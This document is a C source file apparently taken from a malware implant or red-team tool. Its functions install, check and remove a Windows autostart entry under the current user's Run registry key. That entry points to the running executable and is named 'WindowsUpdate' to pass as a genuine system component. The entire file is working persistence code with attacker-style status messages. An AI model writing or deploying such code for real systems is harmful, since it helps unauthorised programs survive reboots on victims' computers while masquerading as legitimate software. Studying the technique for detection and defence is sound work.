#include "persistence.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

#define REGISTRY_PATH "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
#define REGISTRY_NAME "WindowsUpdate"

int persistence_install(void) {
    HKEY hkey = NULL;
    char exe_path[MAX_PATH] = {0};
    DWORD size = MAX_PATH;

    if (!GetModuleFileNameA(NULL, exe_path, size)) {
        printf("[-] Failed to get module path\n");
        return -1;
    }

    printf("[*] Installing persistence: %s\n", exe_path);

    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER, REGISTRY_PATH, 0, KEY_WRITE, &hkey);
    if (result != ERROR_SUCCESS) {
        printf("[-] Failed to open registry key: %ld\n", result);
        return -1;
    }

    result = RegSetValueExA(hkey, REGISTRY_NAME, 0, REG_SZ,
                            (LPBYTE)exe_path, (DWORD)strlen(exe_path) + 1);

    if (result == ERROR_SUCCESS) {
        printf("[+] Persistence installed successfully\n");
        printf("[+] Registry key: HKEY_CURRENT_USER\\%s\\%s\n", REGISTRY_PATH, REGISTRY_NAME);
    } else {
        printf("[-] Failed to set registry value: %ld\n", result);
    }

    RegCloseKey(hkey);
    return result == ERROR_SUCCESS ? 0 : -1;
}

int persistence_remove(void) {
    HKEY hkey = NULL;

    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER, REGISTRY_PATH, 0, KEY_WRITE, &hkey);
    if (result != ERROR_SUCCESS) {
        printf("[-] Failed to open registry key\n");
        return -1;
    }

    result = RegDeleteValueA(hkey, REGISTRY_NAME);

    if (result == ERROR_SUCCESS) {
        printf("[+] Persistence removed\n");
    } else {
        printf("[-] Failed to remove registry value: %ld\n", result);
    }

    RegCloseKey(hkey);
    return result == ERROR_SUCCESS ? 0 : -1;
}

int persistence_is_installed(void) {
    HKEY hkey = NULL;
    char value[MAX_PATH] = {0};
    DWORD size = MAX_PATH;

    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER, REGISTRY_PATH, 0, KEY_READ, &hkey);
    if (result != ERROR_SUCCESS) {
        return 0;
    }

    result = RegQueryValueExA(hkey, REGISTRY_NAME, NULL, NULL, (LPBYTE)value, &size);

    RegCloseKey(hkey);

    if (result == ERROR_SUCCESS) {
        printf("[*] Persistence already installed\n");
        return 1;
    }
    return 0;
}
